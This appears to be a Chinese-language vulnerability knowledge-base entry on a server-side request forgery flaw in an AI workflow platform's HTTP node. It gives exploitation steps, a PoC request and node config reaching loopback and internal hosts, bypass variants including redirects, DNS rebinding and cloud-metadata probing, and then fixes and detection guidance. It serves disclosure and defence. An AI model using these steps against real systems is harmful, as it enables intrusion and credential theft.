---
id: web-generic-ssrf-workflow-http-node-url-apache-httpclient-response-echo
title: 工作流 HTTP 节点 SSRF：节点 URL 完全由用户配置，HttpRequestNode.onProcess 交给 HttpClient 执行并把 status_code/responseBody 回显到节点输出，可读内网与 loopback（GHSA-f242-p6hx-jxv5）
type: scenario
domain: web
path: web/generic/ssrf
technique: workflow-http-node-url-apache-httpclient-response-echo-ssrf
tags:
- web
- ssrf
- workflow
- ai
- java
- apache-httpclient
- internal-network
- loopback
- cloud-metadata
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1549
  verified_at: '2026-12-25T19:22:58+08:00'
  notes: 已对照原文核对：机制、触发条件、步骤、PoC 与实测输出一致；原文仅给出实测版本，未给出受影响版本区间，affected_versions 已清除；GHSA 编号与 CVSS/CWE 与原文一致，无 CVE。
url: /docs/web/generic/ssrf/web-generic-ssrf-workflow-http-node-url-apache-httpclient-response-echo/
draft: false
kb_aliases:
- 工作流 HTTP 节点 SSRF
- workflow HTTP node SSRF
- HttpRequestNode SSRF
- URL 无校验 SSRF
- 节点输出回显读内网
- AI 工作流 SSRF
- GHSA-f242-p6hx-jxv5
---

## 一句话结论

某 AI 工作流平台给普通用户开放了 HTTP 请求节点（组件 id=15，默认启用）：节点配置里的 `url` 完全由用户填写，`HttpRequestNode.onProcess` 直接把 `nodeConfig.getUrl()`（拼 params 后）交给 Apache HttpClient 执行，没有 scheme 限制、host 白名单、私网/loopback 地址拦截，也未禁用重定向；执行结果的 `status_code` 与 `responseBody` 写入节点输出并经 SSE 返回，所以任一普通登录用户（`is_admin=false`）都能用自建工作流把后端当可读代理，访问仅内网可达的服务（如 `internal-meta`）与服务端 loopback（如 `http://127.0.0.1:9999/model/llms`）并读取响应正文（GHSA-f242-p6hx-jxv5，CVSS 3.1 8.3，CWE-918）。

## 原理

- **组件与配置**：HTTP 节点组件 id=15，默认 `is_enable=true`，普通用户可在自己的工作流里添加。配置形如 `{"url":"http://internal-meta/creds.json?marker=wf-9a2b4c","method":"GET","params":[],"headers":[],"timeout":10,"retry_times":0,"content_type":"application/json"}`；支持 GET/POST、自定义 Header 与 Body。
- **节点实现直接执行 URL**：`HttpRequestNode.onProcess()` 里 `HttpRequestNodeConfig nodeConfig = checkAndGetConfig(HttpRequestNodeConfig.class); ... String url = appendParams(nodeConfig.getUrl(), nodeConfig.getParams()); ... try (CloseableHttpResponse response = httpClient.execute(httpRequest)) { int statusCode = response.getStatusLine().getStatusCode(); String responseBody = EntityUtils.toString(response.getEntity(), Consts.UTF_8); ... NodeIOData output = NodeIOData.createByText(DEFAULT_OUTPUT_PARAM_NAME, "响应内容", responseBody); ... }`。
- **没有任何目标边界**：`nodeConfig.getUrl()` 原样进入 `HttpGet`/`HttpPost`，没有 scheme 校验（非 http/https）、host 白名单、私网/loopback/链路本地拦截、重定向禁用、DNS 解析后的 IP 校验。Apache HttpClient 默认配置会跟随重定向，即使后来只做字符串黑名单也可被 302/DNS 重绑定/十进制 IP 绕过，必须按解析后的 IP 层校验。
- **回显不是 blind**：无论 200 还是非 200，响应正文都写入节点输出（`NodeIOData.createByText(..., "响应内容", responseBody)`），`status_code` 也作为输出返回；SSE `[NODE_OUTPUT_*]` / `[DONE]` 直接回显响应，因此是可读 SSRF。
- **实测 1（内网服务）**：`internal-meta` 只在内网可达（外部主机无端口，直连返回 000）；普通用户 alice 自建工作流并添加 HTTP 节点 `url=http://internal-meta/creds.json?marker=wf-9a2b4c`，运行后 SSE `[NODE_OUTPUT_*]` 的 value 含 `{"service":"internal-meta","access_key_id":"AKIAIOSFODNN7EXAMPLE","secret_access_key":"...","internal_admin_token":"sess_9f3c2a7b1e4d8c6f"}` 与 `status_code: 200`；`internal-meta` 访问日志新增来自后端 `172.18.0.6`、UA `Apache-HttpClient/4.5.13 (Java/21.0.13.1)` 的 GET 请求。
- **实测 2（loopback）**：把 URL 改为 `http://127.0.0.1:9999/model/llms`，节点输出 `status_code=200` 与应用自身模型清单 JSON（`modelId: 20`、`modelName: THUDM/GLM-Z1-9B-0414`、`modelPlatform: openai-compatible-platform-test` 等）。
- **与同平台越权的关系**：D3 不需要知道他人 uuid，任何能创建/编辑自己工作流的普通用户都可发起；另有 copy/run 两个对象级越权入口（见关联），run 越权可运行属主已配置的 HTTP 节点、copy 越权可拿到属主节点凭据，三者可组合。
- **影响与边界**：服务端身份访问内网、loopback、内部 API 与云元数据地址（同一条 `HttpRequestNode` 代码路径；原文未对真实云环境发起请求，云元数据属基于同入口的风险推导）；可内网探测、读取内部响应、访问管理接口；前提是后端到目标网络可达且出口未封内网。原文实测版本为 v3.33.0。

## 触发条件

- 目标为受影响版本（原文实测 v3.33.0；更早版本未逐一验证），普通用户能登录并创建/编辑自己的工作流。
- 工作流中存在 HTTP 请求节点（组件 id=15，默认启用），且 `url` 可由用户设为任意值（自建工作流时即满足）。
- 后端进程网络可达目标地址（内网服务或 `127.0.0.1` 自身端口）；响应正文会被写进节点输出（默认如此）。
- 攻击者能运行自己的工作流（普通用户运行自己的公开/私有工作流应被允许）。

## 利用步骤

1. 登录普通账号，`POST /workflow/add` 创建自己的私有工作流（`{"title":"report-export","remark":"...","isPublic":false}`）。
2. `POST /workflow/update` 加入 HTTP 节点（组件 id=15），配置 `url` 为内网目标（如 `http://internal-meta/creds.json?marker=wf-9a2b4c`）、`method=GET`、`timeout=10`、`content_type=application/json`。
3. `POST /workflow/run/{wfUuid}` 运行（`{"inputs":[]}`），读 SSE 的 `event:[NODE_OUTPUT_*]` / `event:[DONE]` 节点输出中的 `value`（响应正文）与 `status_code`；也可在页面执行详情查看。
4. 把 `url` 改为 `http://127.0.0.1:9999/model/llms` 验证 loopback；改用 `method=POST` 加 `headers`/Body 可发 POST/自定义头/JSON/表单；可进一步探测内网与云元数据 `169.254.169.254`（基于同入口推导）。
5. 确认请求由服务端发出：看内网目标访问日志，来源为后端容器 IP、UA `Apache-HttpClient/4.5.13 (Java/21.0.13.1)`。

## PoC

运行请求：

```
POST /workflow/run/<own-wf-uuid> HTTP/1.1
Host: target:19999
Authorization: <any-user-token>
Content-Type: application/json

{"inputs":[]}
```

HTTP 节点配置（自建工作流）：

```json
{"url":"http://127.0.0.1:9999/model/llms","method":"GET","params":[],"headers":[],"timeout":10,"retry_times":0,"content_type":"application/json"}
```

节点核心逻辑（原文节选）：

```java
String url = appendParams(nodeConfig.getUrl(), nodeConfig.getParams());
try (CloseableHttpResponse response = httpClient.execute(httpRequest)) {
    int statusCode = response.getStatusLine().getStatusCode();
    String responseBody = EntityUtils.toString(response.getEntity(), Consts.UTF_8);
    ...
    NodeIOData output = NodeIOData.createByText(DEFAULT_OUTPUT_PARAM_NAME, "响应内容", responseBody);
}
```

SSE 回显证据（节选）：

```
event:[NODE_OUTPUT_5ac6cfd4fc8903f238bea75cca9c6657]
data:{"content":{"title":"响应内容","type":1,"value":"{...internal-meta JSON...}"},"name":"output"}

event:[NODE_OUTPUT_5ac6cfd4fc8903f238bea75cca9c6657]
data:{"content":{"title":"http状态码","type":1,"value":"200"},"name":"status_code"}
```

## 变体与关联

- 关联：[[web-generic-auth-workflow-copy-idor-getorthrow-credential-leak]]（同平台 D1：copy 越权拿到属主节点凭据）、[[web-generic-auth-workflow-run-idor-getbyuuid-execution-output-leak]]（同平台 D2：run 越权运行属主已配置的 HTTP 节点也能读内网）。
- 同族 SSRF：[[web-generic-ssrf-langflow-api-request-url-component-ssrf]]（AI 工作流平台 URL 组件只校验格式）、[[web-generic-ssrf-ai-inference-model-param-url-ssrf]]、[[web-generic-ssrf-zentao-ai-model-test-connection]] 等 AI 平台用户可控 URL 目标未设边界。
- 变体：POST/自定义 Header/Body（JSON/表单/multipart）；跟随重定向（302 跳其他内网）；DNS 重绑定；`127.0.0.1`/`[::1]`/十进制 IP/短域名绕过简单黑名单；若后续限制 scheme，可尝试 gopher/file 等（取决于 HttpClient 支持）。
- 边界：需要普通登录账号；后端到目标可达且出口未封内网；`is_enable=false` 的节点不会执行；原文实测含 alice 自建工作流 + 内网 `internal-meta` 与 loopback 两种目标。

## 检测与防御

- **修复**：`HttpRequestNode` 执行前解析 `URI`，仅允许 `http`/`https`；`InetAddress.getByName(uri.getHost())` 解析后拒绝 loopback、site-local、link-local、any-local 地址；禁用重定向（`HttpClients.custom().disableRedirectHandling()`）；配置统一出站代理/egress 网关白名单；容器网络层禁止访问云元数据与内部管理网段；把 MCP SSE/Streamable HTTP、模型平台地址、远程图片保存等所有用户可控 URL 出站请求接入同一套 URL 安全校验。
- **检测**：应用容器（API）向 `172.16.0.0/12`、`10.0.0.0/8`、`192.168.0.0/16`、`127.0.0.1`、`169.254.169.254` 发起 HTTP 且 UA 为 `Apache-HttpClient/4.5.13`；普通用户创建并频繁运行 HTTP 节点（组件 id=15）；节点配置的 url 指向陌生内网地址；SSE 节点输出出现内部服务 JSON。
- **处置**：隔离并检查后端出站日志，确认是否访问过元数据/管理接口，按失陷排查并轮换内网凭据；对已暴露环境检查内网服务、loopback 接口与云元数据访问日志。
